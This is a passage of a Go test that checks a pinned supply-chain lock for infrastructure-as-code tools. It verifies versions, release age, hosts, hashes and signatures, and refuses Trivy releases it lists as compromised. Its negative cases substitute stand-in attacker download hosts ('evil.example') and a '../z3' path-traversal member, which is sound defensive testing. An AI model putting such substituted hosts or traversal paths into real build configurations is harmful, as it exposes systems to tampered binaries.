package archtest

import (
	"archive/zip"
	"bytes"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"maps"
	"net/url"
	"os"
	"path"
	"path/filepath"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"
)

// ADR 0014 D15 (T6, T143), plan M3-T02: the lock of the IaC toolchain,
// checked here by its own reading, independent of validate.LoadToolchain.

const iacLockPath = "scripts/iac-tools.lock.json"

// hashicorpKey is the fingerprint of the key that signs the SHA256SUMS of
// the providers on releases.hashicorp.com (HashiCorp Security).
const hashicorpKey = "C874011F0AB405110D02105534365D9472D7468F"

// compromisedTrivy are the Trivy versions of advisory GHSA-69fq-xp46-6x23
// (March 2026 supply chain attack, risk R3 of plan M3).
var compromisedTrivy = []string{"0.69.4", "0.69.5", "0.69.6"}

var (
	lockSemverRe   = regexp.MustCompile(`^[0-9]+\.[0-9]+\.[0-9]+$`)
	lockDateRe     = regexp.MustCompile(`^[0-9]{4}-[0-9]{2}-[0-9]{2}$`)
	lockHexRe      = regexp.MustCompile(`^[0-9a-f]{64}$`)
	lockNameRe     = regexp.MustCompile(`^[a-z][a-z0-9-]{0,62}$`)
	lockKeyRe      = regexp.MustCompile(`^[0-9A-F]{40}$`)
	lockIdentityRe = regexp.MustCompile(`^https://github\.com/[a-z0-9-]+/[a-z0-9-]+/\.github/workflows/[a-z0-9-]+\.ya?ml@refs/(tags|heads)/v[0-9.]+$`)
	lockSourceRe   = regexp.MustCompile(`^registry\.opentofu\.org/hashicorp/([a-z0-9-]+)$`)
	lockPluginRe   = regexp.MustCompile(`^github\.com/terraform-linters/tflint-ruleset-[a-z0-9]+$`)
	lockH1Re       = regexp.MustCompile(`^h1:[A-Za-z0-9+/]{43}=$`)
	// lockAssetRe is the file name of a release asset (obligation (hl)): one
	// path segment, never . or .., no escape, no separator.
	lockAssetRe = regexp.MustCompile(`^[A-Za-z0-9][A-Za-z0-9._-]{0,127}$`)
)

// lockToolRepos freezes the github.com repository of each tool of the lock:
// a tool of another owner, under the same name, is refused.
var lockToolRepos = map[string]string{
	"tofu":                   "opentofu/opentofu",
	"tflint":                 "terraform-linters/tflint",
	"tflint-ruleset-aws":     "terraform-linters/tflint-ruleset-aws",
	"tflint-ruleset-azurerm": "terraform-linters/tflint-ruleset-azurerm",
	"trivy":                  "aquasecurity/trivy",
	"z3":                     "Z3Prover/z3",
}

func keysOf(m map[string]any) []string { return slices.Sorted(maps.Keys(m)) }

// asString is v as a string, "" when it is not one.
func asString(v any) string { str, _ := v.(string); return str }

// checkIaCLock applies D15 to the lock src, today being the date of the check.
func checkIaCLock(src []byte, today time.Time) []string {
	var problems problemList
	dec := json.NewDecoder(bytes.NewReader(src))
	dec.UseNumber()
	var lock map[string]any
	if err := dec.Decode(&lock); err != nil {
		problems.addf("%s: %v", iacLockPath, err)
		return problems
	}
	if dec.More() {
		problems.addf("%s: data after the lock object", iacLockPath)
	}
	if k := keysOf(lock); !slices.Equal(k, []string{"checkov", "date", "hosts", "lock_version", "min_age_days", "platform", "providers", "tools"}) {
		problems.addf("lock keys %q, want exactly checkov date hosts lock_version min_age_days platform providers tools", k)
		return problems
	}
	if lock["lock_version"] != json.Number("3") || lock["platform"] != "linux_amd64" {
		problems.addf("lock_version %v platform %v, want 3 and linux_amd64", lock["lock_version"], lock["platform"])
	}
	date, _ := lock["date"].(string)
	lockDay, err := time.Parse(time.DateOnly, date)
	if err != nil || lockDay.After(today) {
		problems.addf("lock date %q: want a past date YYYY-MM-DD", date)
	}
	ageNumber, _ := lock["min_age_days"].(json.Number)
	minAge, err := ageNumber.Int64()
	if err != nil || minAge < 14 {
		problems.addf("min_age_days %v, want at least 14", lock["min_age_days"])
	}
	hosts, _ := lock["hosts"].([]any)
	var hostList []string
	for _, h := range hosts {
		s, _ := h.(string)
		if s != "github.com" && s != "releases.hashicorp.com" && s != "files.pythonhosted.org" {
			problems.addf("host %q outside the closed list github.com, releases.hashicorp.com, files.pythonhosted.org", s)
		}
		hostList = append(hostList, s)
	}
	published := func(what string, v any) {
		s, _ := v.(string)
		d, err := time.Parse(time.DateOnly, s)
		if err != nil || !lockDateRe.MatchString(s) {
			problems.addf("%s: published %q is not a date", what, s)
			return
		}
		if d.After(lockDay.AddDate(0, 0, -int(minAge))) {
			problems.addf("%s: published %s, less than %d days before the lock date %s", what, s, minAge, date)
		}
	}
	httpsOn := func(what string, v any) string {
		s, _ := v.(string)
		u, err := url.Parse(s)
		if err != nil || u.Scheme != "https" || !slices.Contains(hostList, u.Host) || u.User != nil || u.RawQuery != "" || u.Fragment != "" {
			problems.addf("%s: url %q, want https on a listed host, no credentials, query or fragment", what, s)
			return ""
		}
		return u.Path
	}
	signature := func(what string, v any, wantKey string) {
		sig, _ := v.(map[string]any)
		if sig == nil || !slices.Equal(keysOf(sig), []string{"checked", "identity", "issuer", "key", "kind", "note"}) {
			problems.addf("%s: signature keys %q, want checked identity issuer key kind note", what, keysOf(sig))
			return
		}
		checked, _ := sig["checked"].(string)
		if !lockDateRe.MatchString(checked) {
			problems.addf("%s: signature checked %q is not a date", what, checked)
		}
		key, _ := sig["key"].(string)
		identity, _ := sig["identity"].(string)
		issuer, _ := sig["issuer"].(string)
		switch sig["kind"] {
		case "gpg":
			if !lockKeyRe.MatchString(key) || identity != "" || issuer != "" || (wantKey != "" && key != wantKey) {
				problems.addf("%s: gpg signature key %q, identity %q, issuer %q", what, key, identity, issuer)
			}
		case "cosign-keyless":
			if key != "" || !lockIdentityRe.MatchString(identity) || issuer != "https://token.actions.githubusercontent.com" || wantKey != "" {
				problems.addf("%s: cosign signature identity %q, issuer %q, key %q", what, identity, issuer, key)
			}
		case "none":
			// ADR 0017 D5 and Q5: Z3 publishes no signature; its sums are
			// checked by a human (H-tools-lock) and its note names the license.
			note, _ := sig["note"].(string)
			if what != "tool z3" || key != "" || identity != "" || issuer != "" || !strings.Contains(note, "MIT") {
				problems.addf("%s: unsigned release admitted for z3 only, with a note naming its MIT license", what)
			}
		default:
			problems.addf("%s: signature kind %v, want gpg, cosign-keyless or none (z3)", what, sig["kind"])
		}
	}

	tools, _ := lock["tools"].([]any)
	seen := map[string]bool{}
	for i, x := range tools {
		tl, _ := x.(map[string]any)
		name, _ := tl["name"].(string)
		what := "tool " + name
		if !lockNameRe.MatchString(name) || seen[name] {
			problems.addf("tools[%d]: name %q invalid or repeated", i, name)
		}
		seen[name] = true
		want := []string{"archive", "binary", "binary_sha256", "kind", "member", "name", "published", "sha256", "signature", "tag", "url", "version"}
		if tl["kind"] == "tflint-plugin" {
			want = append(want, "plugin_source")
			slices.Sort(want)
			if s, _ := tl["plugin_source"].(string); !lockPluginRe.MatchString(s) || !strings.HasSuffix(s, "/"+name) {
				problems.addf("%s: plugin_source %q", what, s)
			}
		} else if tl["kind"] != "tool" {
			problems.addf("%s: kind %v, want tool or tflint-plugin", what, tl["kind"])
		}
		if k := keysOf(tl); !slices.Equal(k, want) {
			problems.addf("%s: keys %q, want %q", what, k, want)
			continue
		}
		version, _ := tl["version"].(string)
		if !lockSemverRe.MatchString(version) {
			problems.addf("%s: version %q is not exact", what, version)
		}
		if name == "trivy" && slices.Contains(compromisedTrivy, version) {
			problems.addf("%s: version %s is a compromised release (GHSA-69fq-xp46-6x23)", what, version)
		}
		// ADR 0017 D5: the release tag is v<version>, z3-<version> for z3.
		tag, _ := tl["tag"].(string)
		wantTag := "v" + version
		if name == "z3" {
			wantTag = "z3-" + version
		}
		if tag != wantTag {
			problems.addf("%s: tag %q, want %q", what, tag, wantTag)
		}
		// The member is the binary itself, or for z3 the binary of its
		// x64 glibc directory: never a path out of the archive.
		member, _ := tl["member"].(string)
		bin, _ := tl["binary"].(string)
		if (name != "z3" && member != bin) || (name == "z3" && !regexp.MustCompile(`^z3-`+regexp.QuoteMeta(version)+`-x64-glibc-2\.[0-9]{2}/bin/z3$`).MatchString(member)) {
			problems.addf("%s: member %q", what, member)
		}
		if p := httpsOn(what, tl["url"]); p != "" {
			if !strings.Contains(p, "/"+tag+"/") {
				problems.addf("%s: url path %q does not name %s", what, p, tag)
			}
			repo, ok := lockToolRepos[name]
			asset, isAsset := strings.CutPrefix(p, "/"+repo+"/releases/download/"+tag+"/")
			if !ok || !isAsset || !lockAssetRe.MatchString(asset) || strings.Contains(asString(tl["url"]), "%") {
				problems.addf("%s: url path %q is not exactly a release asset of the frozen repository %q (obligation (hl))", what, p, repo)
			}
		}
		for _, h := range []string{"sha256", "binary_sha256"} {
			if s, _ := tl[h].(string); !lockHexRe.MatchString(s) {
				problems.addf("%s: %s %q is not a lowercase SHA-256", what, h, s)
			}
		}
		if a := tl["archive"]; a != "zip" && a != "tar.gz" {
			problems.addf("%s: archive %v", what, a)
		}
		if b, _ := tl["binary"].(string); !lockNameRe.MatchString(b) {
			problems.addf("%s: binary %q", what, b)
		}
		published(what, tl["published"])
		signature(what, tl["signature"], "")
	}
	for _, need := range []string{"tofu", "tflint", "tflint-ruleset-aws", "tflint-ruleset-azurerm", "trivy", "z3"} {
		if !seen[need] {
			problems.addf("tool %s missing from the lock", need)
		}
	}

	providers, _ := lock["providers"].([]any)
	seenP := map[string]bool{}
	for i, x := range providers {
		pv, _ := x.(map[string]any)
		source, _ := pv["source"].(string)
		what := "provider " + source
		m := lockSourceRe.FindStringSubmatch(source)
		if m == nil || seenP[source] {
			problems.addf("providers[%d]: source %q invalid or repeated", i, source)
			continue
		}
		seenP[source] = true
		if k := keysOf(pv); !slices.Equal(k, []string{"h1", "published", "sha256", "signature", "source", "url", "version"}) {
			problems.addf("%s: keys %q", what, k)
			continue
		}
		version, _ := pv["version"].(string)
		if !lockSemverRe.MatchString(version) {
			problems.addf("%s: version %q is not exact", what, version)
		}
		want := "https://releases.hashicorp.com/terraform-provider-" + m[1] + "/" + version + "/terraform-provider-" + m[1] + "_" + version + "_linux_amd64.zip"
		if pv["url"] != want {
			problems.addf("%s: url %v, want %s", what, pv["url"], want)
		}
		httpsOn(what, pv["url"])
		if s, _ := pv["sha256"].(string); !lockHexRe.MatchString(s) {
			problems.addf("%s: sha256 %q", what, s)
		}
		// T156: the h1 hash of the package, written in the .terraform.lock.hcl
		// of each root, is what makes OpenTofu refuse an unpacked package.
		if s, _ := pv["h1"].(string); !lockH1Re.MatchString(s) {
			problems.addf("%s: h1 %q, want h1: and a base64 SHA-256", what, s)
		}
		published(what, pv["published"])
		signature(what, pv["signature"], hashicorpKey)
	}
	for _, need := range []string{"aws", "azurerm", "helm"} {
		if !seenP["registry.opentofu.org/hashicorp/"+need] {
			problems.addf("provider hashicorp/%s missing from the lock", need)
		}
	}
	checkCheckovSection(&problems, lock["checkov"], lockDay, int(minAge), hostList)
	return problems
}

var (
	lockPEP503Re  = regexp.MustCompile(`^[a-z0-9]+(-[a-z0-9]+)*$`)
	lockPyVerRe   = regexp.MustCompile(`^[0-9]+(\.[0-9]+)*((a|b|rc)[0-9]+)?(\.post[0-9]+)?$`)
	lockWheelURL  = regexp.MustCompile(`^https://files\.pythonhosted\.org/packages/[0-9a-f]{2}/[0-9a-f]{2}/[0-9a-f]{60}/([^/]+)$`)
	lockManyLinux = regexp.MustCompile(`^manylinux_2_([0-9]+)_x86_64$`)
	lockCPTag     = regexp.MustCompile(`^cp3([0-9]{1,2})$`)
)

// lockMaxGlibc is the glibc minor of the oldest host covered (ADR 0016 task 0).
const lockMaxGlibc = 28

// wheelPlatformOK reports whether every element of a dotted platform set is
// manylinux x86_64 with a glibc of at most 2.28.
func wheelPlatformOK(set string) bool {
	for _, p := range strings.Split(set, ".") {
		switch p {
		case "manylinux1_x86_64", "manylinux2010_x86_64", "manylinux2014_x86_64":
			continue
		}
		m := lockManyLinux.FindStringSubmatch(p)
		if m == nil {
			return false
		}
		if n, err := strconv.Atoi(m[1]); err != nil || n > lockMaxGlibc {
			return false
		}
	}
	return true
}

// wheelTagsOK reports whether py-abi-platform serves every minor of minors
// (ADR 0016 D2).
func wheelTagsOK(py, abi, platform string, minors []string) bool {
	if (py == "py3" || py == "py2.py3") && abi == "none" {
		return platform == "any"
	}
	m := lockCPTag.FindStringSubmatch(py)
	if m == nil || platform == "any" || !wheelPlatformOK(platform) {
		return false
	}
	n, _ := strconv.Atoi(m[1])
	switch abi {
	case "abi3":
		for _, minor := range minors {
			want, err := strconv.Atoi(strings.TrimPrefix(minor, "3."))
			if err != nil || n > want {
				return false
			}
		}
		return true
	case py:
		return len(minors) == 1 && py == "cp3"+strings.TrimPrefix(minors[0], "3.")
	}
	return false
}

// checkCheckovSection applies ADR 0016 D2 to the checkov section of the lock.
func checkCheckovSection(problems *problemList, v any, lockDay time.Time, minAge int, hosts []string) {
	c, _ := v.(map[string]any)
	if k := keysOf(c); !slices.Equal(k, []string{"exception", "minors", "published", "resolved", "version", "wheels"}) {
		problems.addf("checkov keys %q, want exception minors published resolved version wheels", k)
		return
	}
	if !slices.Contains(hosts, "files.pythonhosted.org") {
		problems.addf("checkov: host files.pythonhosted.org missing from hosts")
	}
	version, _ := c["version"].(string)
	exception, _ := c["exception"].(string)
	if exception != "" && len([]rune(exception)) < 20 {
		problems.addf("checkov: exception %q, want empty or a justification of 20 characters at least", exception)
	}
	date := func(what string, v any) (time.Time, bool) {
		s, _ := v.(string)
		d, err := time.Parse(time.DateOnly, s)
		if err != nil || !lockDateRe.MatchString(s) {
			problems.addf("%s: %q is not a date", what, s)
			return time.Time{}, false
		}
		return d, true
	}
	resolved, okR := date("checkov resolved", c["resolved"])
	if okR && resolved.After(lockDay) {
		problems.addf("checkov: resolved %s after the lock date", c["resolved"])
	}
	strs := func(v any) []string {
		xs, _ := v.([]any)
		out := []string{}
		for _, x := range xs {
			s, _ := x.(string)
			out = append(out, s)
		}
		return out
	}
	minors := strs(c["minors"])
	if len(minors) == 0 || (!slices.Equal(minors, []string{"3.11"}) && !slices.Equal(minors, []string{"3.12"}) && !slices.Equal(minors, []string{"3.11", "3.12"})) {
		problems.addf("checkov: minors %q, want a non-empty sorted subset of 3.11 3.12", minors)
	}
	wheels, _ := c["wheels"].([]any)
	if len(wheels) == 0 || len(wheels) > 200 {
		problems.addf("checkov: %d wheels, want 1 to 200", len(wheels))
	}
	perMinor := map[string]map[string]bool{}
	files := map[string]bool{}
	checkovSeen := false
	for i, x := range wheels {
		w, _ := x.(map[string]any)
		name, _ := w["name"].(string)
		what := fmt.Sprintf("checkov wheels[%d] %s", i, name)
		if k := keysOf(w); !slices.Equal(k, []string{"file", "minors", "name", "published", "sha256", "url", "version"}) {
			problems.addf("%s: keys %q", what, k)
			continue
		}
		wv, _ := w["version"].(string)
		file, _ := w["file"].(string)
		if !lockPEP503Re.MatchString(name) || !lockPyVerRe.MatchString(wv) {
			problems.addf("%s: name %q or version %q outside PEP 503 and the version grammar", what, name, wv)
		}
		if files[file] {
			problems.addf("%s: file %q repeated", what, file)
		}
		files[file] = true
		parts := strings.Split(strings.TrimSuffix(file, ".whl"), "-")
		if !strings.HasSuffix(file, ".whl") || len(parts) != 5 || parts[0] != strings.ReplaceAll(name, "-", "_") || parts[1] != wv {
			problems.addf("%s: file %q, want %s-%s-<py>-<abi>-<platform>.whl", what, file, strings.ReplaceAll(name, "-", "_"), wv)
			continue
		}
		u, _ := w["url"].(string)
		if m := lockWheelURL.FindStringSubmatch(u); m == nil || m[1] != file || strings.Contains(u, "%") {
			problems.addf("%s: url %q is not a PyPI file URL of %s", what, u, file)
		}
		if s, _ := w["sha256"].(string); !lockHexRe.MatchString(s) {
			problems.addf("%s: sha256 %q is not a lowercase SHA-256", what, s)
		}
		wm := strs(w["minors"])
		if len(wm) == 0 {
			problems.addf("%s: no minor served", what)
		}
		for _, m := range wm {
			if !slices.Contains(minors, m) {
				problems.addf("%s: minor %q outside the minors of the section", what, m)
				continue
			}
			if perMinor[m] == nil {
				perMinor[m] = map[string]bool{}
			}
			if perMinor[m][name] {
				problems.addf("%s: a second wheel of %s for %s", what, name, m)
			}
			perMinor[m][name] = true
		}
		if !wheelTagsOK(parts[2], parts[3], parts[4], wm) {
			problems.addf("%s: tags %s-%s-%s do not serve %q on manylinux x86_64 glibc 2.%d", what, parts[2], parts[3], parts[4], wm, lockMaxGlibc)
		}
		if d, ok := date(what+" published", w["published"]); ok && okR && exception == "" && d.After(resolved.AddDate(0, 0, -minAge)) {
			problems.addf("%s: published %s, less than %d days before the resolution %s", what, w["published"], minAge, c["resolved"])
		}
		if name == "checkov" {
			if wv != version || !slices.Equal(wm, minors) || w["published"] != c["published"] {
				problems.addf("%s: version %s, minors %q, published %v; want the version, minors and date of the section", what, wv, wm, w["published"])
			}
			checkovSeen = true
		}
	}
	if !checkovSeen {
		problems.addf("checkov: no wheel of checkov in the section")
	}
	var first []string
	for i, m := range minors {
		set := slices.Sorted(maps.Keys(perMinor[m]))
		if i == 0 {
			first = set
		} else if !slices.Equal(set, first) {
			problems.addf("checkov: distributions of %s differ from those of %s", m, minors[0])
		}
	}
}

// validIaCLock is a synthetic lock in the closed form (negative controls).
const validIaCLock = `{
  "lock_version": 3, "date": "2026-11-26", "min_age_days": 14, "platform": "linux_amd64",
  "hosts": ["github.com", "releases.hashicorp.com", "files.pythonhosted.org"],
  "checkov": {"version": "3.4.5", "published": "2026-11-12", "resolved": "2026-11-26", "minors": ["3.11", "3.12"], "exception": "",
    "wheels": [
      {"name": "checkov", "version": "3.4.5", "minors": ["3.11", "3.12"], "file": "checkov-3.4.5-py3-none-any.whl",
       "url": "https://files.pythonhosted.org/packages/09/e3/abababababababababababababababababababababababababababab0001/checkov-3.4.5-py3-none-any.whl",
       "sha256": "eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee", "published": "2026-11-12"},
      {"name": "pyyaml", "version": "6.0.3", "minors": ["3.11"], "file": "pyyaml-6.0.3-cp311-cp311-manylinux2014_x86_64.manylinux_2_17_x86_64.whl",
       "url": "https://files.pythonhosted.org/packages/09/e3/abababababababababababababababababababababababababababab0002/pyyaml-6.0.3-cp311-cp311-manylinux2014_x86_64.manylinux_2_17_x86_64.whl",
       "sha256": "eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee1", "published": "2025-09-25"},
      {"name": "pyyaml", "version": "6.0.3", "minors": ["3.12"], "file": "pyyaml-6.0.3-cp312-cp312-manylinux_2_28_x86_64.whl",
       "url": "https://files.pythonhosted.org/packages/09/e3/abababababababababababababababababababababababababababab0003/pyyaml-6.0.3-cp312-cp312-manylinux_2_28_x86_64.whl",
       "sha256": "eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee2", "published": "2025-09-25"},
      {"name": "rpds-py", "version": "0.29.0", "minors": ["3.11", "3.12"], "file": "rpds_py-0.29.0-cp310-abi3-manylinux_2_17_x86_64.manylinux2014_x86_64.whl",
       "url": "https://files.pythonhosted.org/packages/09/e3/abababababababababababababababababababababababababababab0004/rpds_py-0.29.0-cp310-abi3-manylinux_2_17_x86_64.manylinux2014_x86_64.whl",
       "sha256": "eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee3", "published": "2025-11-12"},
      {"name": "six", "version": "1.17.0", "minors": ["3.11", "3.12"], "file": "six-1.17.0-py2.py3-none-any.whl",
       "url": "https://files.pythonhosted.org/packages/09/e3/abababababababababababababababababababababababababababab0005/six-1.17.0-py2.py3-none-any.whl",
       "sha256": "eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee4", "published": "2024-12-04"}
    ]},
  "tools": [
    {"name": "tofu", "kind": "tool", "version": "1.13.2", "published": "2026-10-21",
     "url": "https://github.com/opentofu/opentofu/releases/download/v1.13.2/tofu_1.13.2_linux_amd64.zip",
     "sha256": "1111111111111111111111111111111111111111111111111111111111111111", "archive": "zip", "tag": "v1.13.2", "member": "tofu", "binary": "tofu",
     "binary_sha256": "2222222222222222222222222222222222222222222222222222222222222222",
     "signature": {"kind": "gpg", "key": "E3E6E43D84CB852EADB0051D0C0AF313E5FD9F80", "identity": "", "issuer": "", "checked": "2026-11-26", "note": ""}},
    {"name": "tflint", "kind": "tool", "version": "0.66.0", "published": "2026-11-08",
     "url": "https://github.com/terraform-linters/tflint/releases/download/v0.66.0/tflint_linux_amd64.zip",
     "sha256": "3333333333333333333333333333333333333333333333333333333333333333", "archive": "zip", "tag": "v0.66.0", "member": "tflint", "binary": "tflint",
     "binary_sha256": "4444444444444444444444444444444444444444444444444444444444444444",
     "signature": {"kind": "cosign-keyless", "key": "", "identity": "https://github.com/terraform-linters/tflint/.github/workflows/release.yml@refs/tags/v0.66.0", "issuer": "https://token.actions.githubusercontent.com", "checked": "2026-11-26", "note": ""}},
    {"name": "tflint-ruleset-aws", "kind": "tflint-plugin", "plugin_source": "github.com/terraform-linters/tflint-ruleset-aws", "version": "0.50.0", "published": "2026-10-23",
     "url": "https://github.com/terraform-linters/tflint-ruleset-aws/releases/download/v0.50.0/tflint-ruleset-aws_linux_amd64.zip",
     "sha256": "5555555555555555555555555555555555555555555555555555555555555555", "archive": "zip", "tag": "v0.50.0", "member": "tflint-ruleset-aws", "binary": "tflint-ruleset-aws",
     "binary_sha256": "6666666666666666666666666666666666666666666666666666666666666666",
     "signature": {"kind": "gpg", "key": "2DA7A4B11347B217385231D1131A2054C7B3FB65", "identity": "", "issuer": "", "checked": "2026-11-26", "note": ""}},
    {"name": "tflint-ruleset-azurerm", "kind": "tflint-plugin", "plugin_source": "github.com/terraform-linters/tflint-ruleset-azurerm", "version": "0.33.0", "published": "2026-10-25",
     "url": "https://github.com/terraform-linters/tflint-ruleset-azurerm/releases/download/v0.33.0/tflint-ruleset-azurerm_linux_amd64.zip",
     "sha256": "7777777777777777777777777777777777777777777777777777777777777777", "archive": "zip", "tag": "v0.33.0", "member": "tflint-ruleset-azurerm", "binary": "tflint-ruleset-azurerm",
     "binary_sha256": "8888888888888888888888888888888888888888888888888888888888888888",
     "signature": {"kind": "gpg", "key": "2DA7A4B11347B217385231D1131A2054C7B3FB65", "identity": "", "issuer": "", "checked": "2026-11-26", "note": ""}},
    {"name": "trivy", "kind": "tool", "version": "0.76.1", "published": "2026-10-21",
     "url": "https://github.com/aquasecurity/trivy/releases/download/v0.76.1/trivy_0.76.1_Linux-64bit.tar.gz",
     "sha256": "9999999999999999999999999999999999999999999999999999999999999999", "archive": "tar.gz", "tag": "v0.76.1", "member": "trivy", "binary": "trivy",
     "binary_sha256": "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
     "signature": {"kind": "cosign-keyless", "key": "", "identity": "https://github.com/aquasecurity/trivy/.github/workflows/reusable-release.yaml@refs/tags/v0.76.1", "issuer": "https://token.actions.githubusercontent.com", "checked": "2026-11-26", "note": ""}},
    {"name": "z3", "kind": "tool", "version": "5.4.1", "published": "2026-11-10",
     "url": "https://github.com/Z3Prover/z3/releases/download/z3-5.4.1/z3-5.4.1-x64-glibc-2.39.zip",
     "sha256": "b548bac48ef2452b4e09ea2945cf4b011d5f43fcf39e4799df268ee7e0769d85", "archive": "zip", "tag": "z3-5.4.1", "member": "z3-5.4.1-x64-glibc-2.39/bin/z3", "binary": "z3",
     "binary_sha256": "2bb3e9e79cf9e256ac703f5c7cfb5e68958bdb74a372275ecd59828446f4a59e",
     "signature": {"kind": "none", "key": "", "identity": "", "issuer": "", "checked": "2026-12-02", "note": "No signature published by Z3Prover; MIT license; sums checked by a human (H-tools-lock)"}}
  ],
  "providers": [
    {"source": "registry.opentofu.org/hashicorp/aws", "version": "6.72.0", "published": "2026-11-04",
     "url": "https://releases.hashicorp.com/terraform-provider-aws/6.72.0/terraform-provider-aws_6.72.0_linux_amd64.zip",
     "sha256": "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb", "h1": "h1:v8OGTOUuY1sbRr4VDjYW7ypqV5NBB1cosUY5LrcwqTs=",
     "signature": {"kind": "gpg", "key": "C874011F0AB405110D02105534365D9472D7468F", "identity": "", "issuer": "", "checked": "2026-11-26", "note": ""}},
    {"source": "registry.opentofu.org/hashicorp/azurerm", "version": "5.13.0", "published": "2026-11-05",
     "url": "https://releases.hashicorp.com/terraform-provider-azurerm/5.13.0/terraform-provider-azurerm_5.13.0_linux_amd64.zip",
     "sha256": "cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc", "h1": "h1:zjDGZDtBxgHrgAEPmK+zZnupOWTHNbGY5VoxwiJXIqk=",
     "signature": {"kind": "gpg", "key": "C874011F0AB405110D02105534365D9472D7468F", "identity": "", "issuer": "", "checked": "2026-11-26", "note": ""}},
    {"source": "registry.opentofu.org/hashicorp/helm", "version": "3.3.0", "published": "2026-09-16",
     "url": "https://releases.hashicorp.com/terraform-provider-helm/3.3.0/terraform-provider-helm_3.3.0_linux_amd64.zip",
     "sha256": "dddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddd", "h1": "h1:Qbt2+dtOJty3glPZI9jMCXq82GSAKBk/T2+wBMIdu0c=",
     "signature": {"kind": "gpg", "key": "C874011F0AB405110D02105534365D9472D7468F", "identity": "", "issuer": "", "checked": "2026-11-26", "note": ""}}
  ]
}
`

// TestIaCToolsLockPinned proves D15 (T6, T143) on scripts/iac-tools.lock.json,
// with negative controls on a synthetic lock.
func TestIaCToolsLockPinned(t *testing.T) {
	today := time.Date(2026, 11, 26, 0, 0, 0, 0, time.UTC)
	_, fsys := repoRoot(t)
	t.Run("repository", func(t *testing.T) {
		src, err := readRepoFile(fsys, iacLockPath, "M3-T02")
		if err != nil {
			t.Fatal(err)
		}
		reportProblems(t, checkIaCLock([]byte(src), time.Now().UTC()))
	})
	cases := []struct{ name, old, new, want string }{
		{"valid", "", "", ""},
		{"loose_version", `"version": "1.13.2"`, `"version": "1.13"`, "is not exact"},
		{"too_recent", `"published": "2026-11-08"`, `"published": "2026-11-20"`, "less than 14 days"},
		{"min_age_lowered", `"min_age_days": 14`, `"min_age_days": 3`, "want at least 14"},
		{"future_lock", `"date": "2026-11-26"`, `"date": "2027-01-01"`, "want a past date"},
		{"http_url", `https://github.com/opentofu`, `http://github.com/opentofu`, "want https on a listed host"},
		{"other_host", `https://github.com/aquasecurity/trivy/releases`, `https://evil.example/aquasecurity/trivy/releases`, "want https on a listed host"},
		{"host_added", `"hosts": ["github.com", "releases.hashicorp.com", "files.pythonhosted.org"]`, `"hosts": ["github.com", "releases.hashicorp.com", "files.pythonhosted.org", "evil.example"]`, "outside the closed list"},
		{"lock_version_2", `"lock_version": 3`, `"lock_version": 2`, "want 3 and linux_amd64"},
		// ADR 0017 D5: z3 in the closed set, its tag, its member, its unsigned
		// release admitted with a note naming its license.
		{"z3_missing", `"name": "z3"`, `"name": "z3x"`, "tool z3 missing"},
		{"z3_signature_without_note", `"note": "No signature published by Z3Prover; MIT license; sums checked by a human (H-tools-lock)"`, `"note": ""`, "unsigned"},
		{"unsigned_outside_z3", `"signature": {"kind": "gpg", "key": "E3E6E43D84CB852EADB0051D0C0AF313E5FD9F80", "identity": "", "issuer": "", "checked": "2026-11-26", "note": ""}},
    {"name": "tflint"`, `"signature": {"kind": "none", "key": "", "identity": "", "issuer": "", "checked": "2026-11-26", "note": "MIT"}},
    {"name": "tflint"`, "unsigned"},
		{"z3_tag_other", `"tag": "z3-5.4.1"`, `"tag": "v5.4.1"`, "tag"},
		{"tool_tag_other", `"tag": "v1.13.2"`, `"tag": "v1.13.3"`, "tag"},
		{"z3_member_traversal", `"member": "z3-5.4.1-x64-glibc-2.39/bin/z3"`, `"member": "../z3"`, "member"},
		{"tool_member_other", `"member": "tofu"`, `"member": "tofu2"`, "member"},
		{"checkov_missing", `"checkov": {"version"`, `"checkov-x": {"version"`, "lock keys"},
		{"checkov_host_missing", `"hosts": ["github.com", "releases.hashicorp.com", "files.pythonhosted.org"]`, `"hosts": ["github.com", "releases.hashicorp.com"]`, "files.pythonhosted.org missing"},
		{"checkov_too_recent", `"published": "2024-12-04"`, `"published": "2026-11-20"`, "less than 14 days before the resolution"},
		{"checkov_exception_short", `"exception": ""`, `"exception": "fix"`, "20 characters"},
		{"checkov_resolved_future", `"resolved": "2026-11-26"`, `"resolved": "2026-11-27"`, "after the lock date"},
		{"checkov_minor_unknown", `"minors": ["3.11", "3.12"], "exception"`, `"minors": ["3.11", "3.13"], "exception"`, "subset of 3.11 3.12"},
		{"checkov_url_host", `https://files.pythonhosted.org/packages/09/e3/abababababababababababababababababababababababababababab0005/`, `https://pypi.evil.example/packages/09/e3/abababababababababababababababababababababababababababab0005/`, "not a PyPI file URL"},
		{"checkov_url_other_file", `abab0005/six-1.17.0-py2.py3-none-any.whl"`, `abab0005/six-1.16.0-py2.py3-none-any.whl"`, "not a PyPI file URL"},
		{"checkov_file_other_version", `"file": "six-1.17.0-py2.py3-none-any.whl"`, `"file": "six-1.16.0-py2.py3-none-any.whl"`, "want six-1.17.0"},
		{"checkov_musllinux", `"file": "pyyaml-6.0.3-cp312-cp312-manylinux_2_28_x86_64.whl"`, `"file": "pyyaml-6.0.3-cp312-cp312-musllinux_1_2_x86_64.whl"`, "do not serve"},
		{"checkov_glibc_new", `"file": "pyyaml-6.0.3-cp312-cp312-manylinux_2_28_x86_64.whl"`, `"file": "pyyaml-6.0.3-cp312-cp312-manylinux_2_31_x86_64.whl"`, "do not serve"},
